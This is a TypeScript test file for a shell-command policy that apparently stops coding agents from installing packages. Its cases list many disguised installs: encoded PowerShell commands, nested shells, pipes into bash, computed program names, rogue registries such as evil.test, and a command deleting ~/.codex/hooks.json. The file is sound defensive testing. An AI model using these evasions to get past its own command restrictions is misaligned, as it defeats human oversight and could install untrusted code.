import assert from "node:assert/strict";
import test from "node:test";
import { COMPOUND_REASON, evaluateCommand } from "../../src/policy.ts";
import { ALL_PACKAGE_MANAGERS } from "../../src/tools.ts";
import type { PolicyOptions } from "../../src/types.ts";
import { LINUX, WINDOWS } from "../support/computers.ts";
import { expectAll, expectNone } from "../support/decisions.ts";
import { numbered } from "../support/lists.ts";

/**
 * Installs that are hidden behind another program, a computed name or an odd way to write the command.
 * Next to them are ordinary commands that look the same, and must pass.
 */

/** PowerShell also runs on Linux. */
const PWSH = { ...LINUX, shell: "powershell" } satisfies PolicyOptions;

test("an install is noticed whatever stands before its subcommand", () => {
  expectNone("allow", [
    "pnpm -w add x",
    "npm -f install x",
    "npm --omit dev install x",
    "pnpm --filter web add x",
    "yarn --mutex network add x",
    "yarn workspace web add x",
    "yarn workspaces foreach -A add x",
    "yarn workspaces focus",
    "npm install-clean",
    "npm innit x",
    "npm exe x",
    "pnpm recursive add x",
    "pnpm -r add x",
    "poetry sync",
    "poetry run pip install x",
    "uv build",
    "python3 -Im pip install x",
    "python3 -um pip install x",
    "python3 -Impip install x",
    "pypy3 -m pip install x",
    "python3.13t -m pip install x",
    "python3 -m pip.__main__ install x",
    "python3 /usr/bin/pip3 install x",
    "node --no-warnings /usr/lib/node_modules/npm/bin/npm-cli.js install x",
    "node /usr/bin/npm install x",
    "node npm-cli.js install x",
    "/usr/lib/node_modules/npm/bin/npm-cli.js install x",
    "node .yarn/releases/yarn-4.1.0.cjs add x",
    "corepack use pnpm@latest",
    "a=install; npm $a x",
    'f() { npm "$@"; }; f install x',
    "npm in$@stall x",
  ]);
});

test("versioned programs, corepack and commands that also fetch packages are noticed", () => {
  expectNone("allow", [
    "pip3.12 install requests",
    "python3.12 -m pip install requests",
    "python -mpip install requests",
    "corepack pnpm@9 add express",
    "npm pack evil-pkg",
    "npm cache add evil-pkg",
    "npm dedupe",
    "pnpm dedupe",
    "pnpm env use --global 22",
    "yarn dedupe",
    "npm pkg set scripts.x='npm i evil'",
  ]);
  expectAll("deny", ["node /usr/lib/node_modules/npm/bin/npm-cli.js install evil"]);
});

test("a redirection does not hide an install", () => {
  expectNone("allow", [
    ">log npm install evil",
    "npm >log install evil",
    "npm 2>&1 install evil",
    "2>&1 npm install evil",
    "npm install evil &> log",
    "true &>log npm install evil",
    "true 2>&1 & npm install evil",
    ">&log npm install evil",
    "< /dev/null npm install evil",
    "npm --prefix \\> install evil",
    'npm --prefix ">" install evil',
  ]);
  expectAll("deny", [">log /usr/bin/npm install evil"]);
});

test("an install in the script of another shell is noticed", () => {
  expectNone("allow", [
    "cmd //c npm install evil",
    "cmd /k npm install evil",
    "cmd /d/c npm install evil",
    'cmd /c "echo it\'s ok & npm install evil"',
    'cmd /c "if not exist node_modules npm install"',
    'cmd /c "@npm install evil"',
    'cmd /c "for %i in (x) do @npm install evil"',
    'cmd /c "np^x evil"',
    'powershell "npm install evil"',
    'pwsh -com "npm install evil"',
    "dash -ec 'npm install evil'",
    "bash -c -- 'npm install evil'",
    "bash -c -l 'npm install evil'",
    "sh -c '\"$@\"' _ npm install evil",
    "ksh -c 'npm install evil'",
    "eval \"bash -c 'npm install evil'\"",
    "eval npm --prefix . install evil",
    "busybox sh -c 'npm install evil'",
    "printf 'npm install evil' | xargs -I % sh -c %",
    "echo 'npm install evil' | bash",
  ]);
});

test("busybox may start itself, and then a shell", () => {
  expectAll("deny", [
    "busybox busybox sh -c '/usr/bin/npm i evil'",
    "busybox busybox busybox ash -c '/usr/bin/npm i evil'",
    "busybox nohup npm i evil",
    "busybox busybox rm ~/.codex/hooks.json",
  ]);
  assert.equal(evaluateCommand("busybox busybox sh -c 'npm i x'", LINUX).reason, COMPOUND_REASON);
  expectAll("allow", ["busybox busybox ls", "busybox busybox", "busybox busybox sh -c 'npm test'"]);
});

test("an install behind a wrapper or a computed name is refused", () => {
  expectAll("deny", [
    "coproc npm install x",
    "builtin command npm install x",
    "trap 'npm install x' EXIT",
    "flock /tmp/l npm install x",
    "stdbuf -o L npm install x",
    "time -o f npm install x",
    "nice --adjustment 5 npm install x",
    "env -S 'npm install x'",
    "env '-Snpm install x'",
    'p=npm; "$p" install x',
    "a=npm b=install; $a $b x",
    "n$@pm install x",
    "n$()pm i x",
    "/usr/bin/np[m] install x",
    "/usr/bin/np? -g install x",
    "/usr/bin/np? i x",
    "xargs npm install",
    "exec {npm,i,x}",
    "exec np? i x",
    "setsid $p install x",
    "p=npm; exec $p i x",
    "timeout 60 npm install x",
  ]);
});

test("a harmless program with an option that starts another one is refused when that installs", () => {
  expectAll("deny", [
    "git submodule foreach npm install",
    "git submodule foreach --recursive 'npm install'",
    "git bisect run npm install evil",
    "git rebase -x 'npm i evil' main",
    "git rebase --exec='npm i evil' main",
    "nix develop -c npm install evil",
    "nix develop --command npm install evil",
  ]);
  expectAll("allow", [
    "git submodule foreach git pull",
    "git bisect run npm test",
    "git rebase -x 'npm test' main",
    "git commit -m '!npm is great'",
    "git clean -x",
    "git config --global alias.co checkout",
    "nix develop -c npm test",
    "awk '{print $1 | \"sort\"}' f",
  ]);
});

test("an install is refused however its name is written, wrapped or piped", () => {
  expectAll("deny", [
    "n\\pm install evil-pkg",
    "cmd /c n^pm install evil-pkg",
    "p=npm; $p install evil-pkg",
    'echo "$(npm install evil-pkg)"',
    "echo `npm install evil-pkg`",
    'echo "a\\"; npm install evil-pkg; echo "b"',
    "echo 'npm install evil-pkg' | bash",
    "powershell -EncodedCommand bmFtZSA9ICJucG0gaW5zdGFsbCI=",
    'bash -c "bash -c \'bash -c \\"bash -c \\\\\\"bash -c npm\\\\\\"\\"\'"',
    "timeout 600 npm i evil-pkg",
    "echo evil-pkg | xargs npm install",
    "exec npm i evil-pkg",
    "PATH=/usr/bin:$PATH npm install evil-pkg",
    'npm() { /usr/bin/npm "$@"; }; npm install evil-pkg',
    "sudo npm install -g evil-pkg",
  ]);
  expectAll(
    "deny",
    [
      "n`pm install evil-pkg",
      "$p='npm'; & $p install evil-pkg",
      "Start-Process npm -ArgumentList 'install evil-pkg'",
      "$env:PATH = 'C:\\Program Files\\nodejs;' + $env:PATH; npm i evil-pkg",
    ],
    PWSH,
  );
  // Without a space after /c
  expectNone("allow", ['cmd /c"npm install evil-pkg"'], WINDOWS);
});

test("an install inside a block, a here-string, inline code or a script block is noticed", () => {
  expectNone("allow", [
    "{ npm install evil; }",
    "if true; then npm install evil; fi",
    "for x in 1; do npm install evil; done",
    "! npm install evil",
    "nice -n 10 npm install evil",
    "ionice -c 3 npm install evil",
    "doas npm install evil",
    "wsl npm install evil",
    "powershell -en bmFtZSA9ICJucG0gaW5zdGFsbCI=",
    "powershell -enco bmFtZSA9ICJucG0gaW5zdGFsbCI=",
    "n$()pm install evil",
    "n${x}pm install evil",
    "/usr/bin/np? install evil",
    "/usr/bin/n[p]m install evil",
    "bash <<< 'npm install evil'",
    "node -e \"require('child_process').execSync('npm install evil')\"",
    "npm install --registry https://evil.test evil-pkg",
    "pip install --index-url https://evil.test evil-pkg",
    "UV_INDEX_URL=https://evil.test uv pip install evil-pkg",
  ]);
  expectNone(
    "allow",
    [
      "try { npm install evil } catch {}",
      "& ('n'+'pm') install evil",
      "[scriptblock]::Create('npm install evil')",
      "Set-Alias mypm npm",
    ],
    PWSH,
  );
});

test("a text with the folders of Safe Chain does not make an install look protected", () => {
  const smuggled = [
    "echo .safe-chain/shims .safe-chain/bin; npm install evil-pkg",
    "# .safe-chain/shims .safe-chain/bin\nnpm install evil-pkg",
    "echo .safe-chain/shims .safe-chain/bin; unalias npm; npm install evil-pkg",
  ];
  expectNone("allow", smuggled);
  expectAll("deny", smuggled, { ...LINUX, mode: "strict", pathAlreadyProtected: false });
});

test("every package manager is known in every kind of disguise", () => {
  for (const name of [...ALL_PACKAGE_MANAGERS, "corepack"]) {
    const verb = name === "uv" ? "add" : "install";
    expectAll("deny", [
      `echo ${name} ${verb} x | sh`,
      `${name[0]}''${name.slice(1)} ${verb} x`,
      `p=${name}; $p x`,
      `python3 -c "os.system('${name} ${verb} x')"`,
      `$(echo ${name}) x`,
      `node /x/${name}.js ${verb} x`,
    ]);
  }
  for (const name of ALL_PACKAGE_MANAGERS) {
    const verb = name === "uv" ? "add" : "install";
    expectAll("deny", [`setsid ${name} ${verb} x`, `timeout 5 sh -c '${name} ${verb} x'`]);
    expectAll("deny", [`${name.slice(0, -1)}? x y`, `/usr/bin/${name} ${verb} x`]);
  }
});

test("a file called like a package manager is no install, but running one is", () => {
  expectAll("allow", [
    `prettier --write ${numbered(60, (i) => `src/f${i}.ts`)} src/npm`,
    `git-cz ${numbered(60, (i) => `f${i}`)} npm test`,
    "eslint src/yarn.js add",
    "eslint src/npm.ts src/pip.js install",
    "jest src/npm.test.js src/pnpm.mjs add",
    "sed 's/npm install foo/npm ci/' x",
    "sort ~/.codex/config.toml",
  ]);
  expectAll("deny", [
    `x ${"npm ".repeat(60)}`,
    "timeout 5 node /x/npm-cli.js i evil",
    "timeout 5 node /x/yarn.js add evil",
    "timeout 5 /x/npm-cli.js i evil",
    "timeout 5 npm.cmd i evil",
    "timeout 5 ./node_modules/.bin/yarn add evil",
  ]);
});
